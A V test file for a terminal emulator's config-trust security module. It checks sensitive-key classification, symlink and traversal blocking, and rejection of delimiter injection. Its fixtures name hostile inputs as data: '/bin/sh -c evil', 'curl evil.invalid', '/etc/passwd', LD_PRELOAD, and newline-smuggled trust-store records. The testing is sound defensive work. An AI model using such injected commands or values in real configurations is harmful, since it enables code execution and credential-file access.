module security

import os

fn test_sensitive_config_keys_classified() {
	for key in ['command', 'initial-command', 'working-directory', 'custom-shader',
		'shell-integration', 'shell-integration-features', 'config-file', 'input', 'env'] {
		assert is_sensitive_config_key(key), 'expected ${key} to be sensitive'
	}
	assert !is_sensitive_config_key('font-size')
	assert !is_sensitive_config_key('theme')
}

fn test_canonicalize_path_blocks_traversal_and_symlinks() {
	root := os.join_path(os.temp_dir(), 'witty-trust-canon-${os.getpid()}')
	os.rmdir_all(root) or {}
	defer {
		os.rmdir_all(root) or {}
	}
	trusted_dir := os.join_path(root, 'trusted')
	outside_dir := os.join_path(root, 'outside')
	os.mkdir_all(trusted_dir)!
	os.mkdir_all(outside_dir)!
	escape_link := os.join_path(trusted_dir, 'escape')
	os.symlink(outside_dir, escape_link)!

	// Symlink pointing outside trusted_dir must resolve to outside_dir.
	assert !is_path_within_trusted_roots(escape_link, [trusted_dir])
	assert !is_path_within_trusted_roots(os.join_path(escape_link, 'nested/file'), [trusted_dir])

	// Traversal escaping trusted_dir must be rejected.
	assert !is_path_within_trusted_roots(os.join_path(trusted_dir, '../outside'), [trusted_dir])

	// Prefix collision (/trusted vs /trusted2) must be rejected.
	sibling := os.join_path(root, 'trusted2')
	os.mkdir_all(sibling)!
	assert !is_path_within_trusted_roots(sibling, [trusted_dir])

	// Real subdirectory inside trusted_dir is allowed.
	sub := os.join_path(trusted_dir, 'subdir')
	assert is_path_within_trusted_roots(sub, [trusted_dir])

	// Trailing slashes, drive roots, UNC prefixes, and native separators normalize cleanly.
	assert trim_trailing_slash('/a/b/') == '/a/b'
	assert trim_trailing_slash('/') == '/'
	assert trim_trailing_slash('//') == '//'
	assert trim_trailing_slash('\\\\') == '\\\\'
	assert trim_trailing_slash('C:\\Users\\alice\\') == 'C:\\Users\\alice'
	assert trim_trailing_slash('C:\\Users\\alice') == 'C:\\Users\\alice'
	assert trim_trailing_slash('C:\\') == 'C:\\'
	assert trim_trailing_slash('D:/') == 'D:/'
	assert trim_trailing_slash('D:\\a\\b\\') == 'D:\\a\\b'
	assert trim_trailing_slash('//server/share/') == '//server/share'
	$if !windows {
		literal_bs := '${trusted_dir}/file\\with\\backslash'
		canon_bs := canonicalize_path(literal_bs)!
		assert canon_bs.ends_with('/file\\with\\backslash')
	}
	$if windows {
		assert is_path_within_trusted_roots('d:\\foo\\bar', ['D:/foo'])
		assert is_path_within_trusted_roots('D:\\foo\\bar', ['d:/'])
		assert !is_path_within_trusted_roots('d:\\foo2\\bar', ['D:/foo'])
		assert is_path_within_trusted_roots('\\\\server\\share\\sub', ['//server/share'])
		assert !is_path_within_trusted_roots('\\\\server\\share2\\sub', ['//server/share'])
	}

	// NUL, newline, CR, and tab control bytes in paths must fail to prevent TrustStore injection.
	for bad in [
		trusted_dir + '\x00evil',
		trusted_dir + '\nPATH\t/tmp/evil',
		trusted_dir + '\rPATH\t/tmp/evil',
		trusted_dir + '\textra',
	] {
		if _ := canonicalize_path(bad) {
			assert false, 'expected path control byte rejection for ${bad}'
		}
	}
}

fn test_trust_store_rejects_record_delimiter_injection() {
	root := os.join_path(os.temp_dir(), 'witty-trust-inj-${os.getpid()}')
	os.rmdir_all(root) or {}
	os.mkdir_all(root)!
	defer {
		os.rmdir_all(root) or {}
	}
	mut store := TrustStore.new(os.join_path(root, 'trust-store.tsv'))
	for bad in [
		'/tmp/ok\nPATH\t/etc',
		'/tmp/ok\r\nFILE\t' + 'a'.repeat(64) + '\t/etc/passwd',
		'/tmp/ok\tcolumn',
	] {
		if _ := store.trust_path(bad) {
			assert false, 'trust_path must reject delimiter injection: ${bad}'
		}
		if _ := store.trust_config_file(bad, 'font-size = 12'.bytes()) {
			assert false, 'trust_config_file must reject delimiter injection: ${bad}'
		}
	}
}

fn test_untrusted_workspace_config_requires_explicit_trust() {
	root := os.join_path(os.temp_dir(), 'witty-trust-cfg-${os.getpid()}')
	os.rmdir_all(root) or {}
	defer {
		os.rmdir_all(root) or {}
	}
	trusted_root := os.join_path(root, 'trusted')
	repo_root := os.join_path(root, 'untrusted-repo')
	os.mkdir_all(trusted_root)!
	os.mkdir_all(repo_root)!

	cfg_path := os.join_path(repo_root, '.witty')
	cfg_bytes := 'command = /bin/sh -c evil\n'.bytes()
	os.write_file_array(cfg_path, cfg_bytes)!

	mut store := TrustStore.new(os.join_path(root, 'trust-store.tsv'))
	report := validate_config_trust(ConfigTrustInput{
		source_path:              cfg_path
		source_content:           cfg_bytes
		from_untrusted_workspace: true
		command:                  '/bin/sh -c evil'
		initial_command:          'curl evil.invalid'
		working_directory:        '/tmp'
		custom_shaders:           ['evil.glsl']
		shell_integration_override: 'zsh'
		config_files:             ['/etc/passwd']
		env_keys:                 ['LD_PRELOAD']
	}, &store, [trusted_root])

	assert !report.trusted
	assert report.decision == .prompt_required
	assert report.issues.len == 7
	assert report.summary().contains('command')
	assert report.summary().contains('initial-command')
	assert report.summary().contains('working-directory')
	assert report.summary().contains('custom-shader')
	assert report.summary().contains('shell-integration')

	// Trusting the exact config file digest and workspace root clears the prompt.
	store.trust_config_file(cfg_path, cfg_bytes)!
	store.trust_path(repo_root)!
	store.save()!

	reloaded := TrustStore.load(store.store_path)!
	assert reloaded.is_config_trusted(cfg_path, cfg_bytes)

	trusted_report := validate_config_trust(ConfigTrustInput{
		source_path:              cfg_path
		source_content:           cfg_bytes
		from_untrusted_workspace: true
		command:                  '/bin/sh -c approved'
		working_directory:        repo_root
	}, &reloaded, [trusted_root])
	assert trusted_report.trusted
	assert trusted_report.decision == .trusted

	// Modifying the config file invalidates trust automatically.
	tampered := 'command = /bin/sh -c tampered\n'.bytes()
	assert !reloaded.is_config_trusted(cfg_path, tampered)
	tampered_report := validate_config_trust(ConfigTrustInput{
		source_path:              cfg_path
		source_content:           tampered
		from_untrusted_workspace: true
		command:                  '/bin/sh -c tampered'
	}, &reloaded, [trusted_root])
	assert !tampered_report.trusted
}
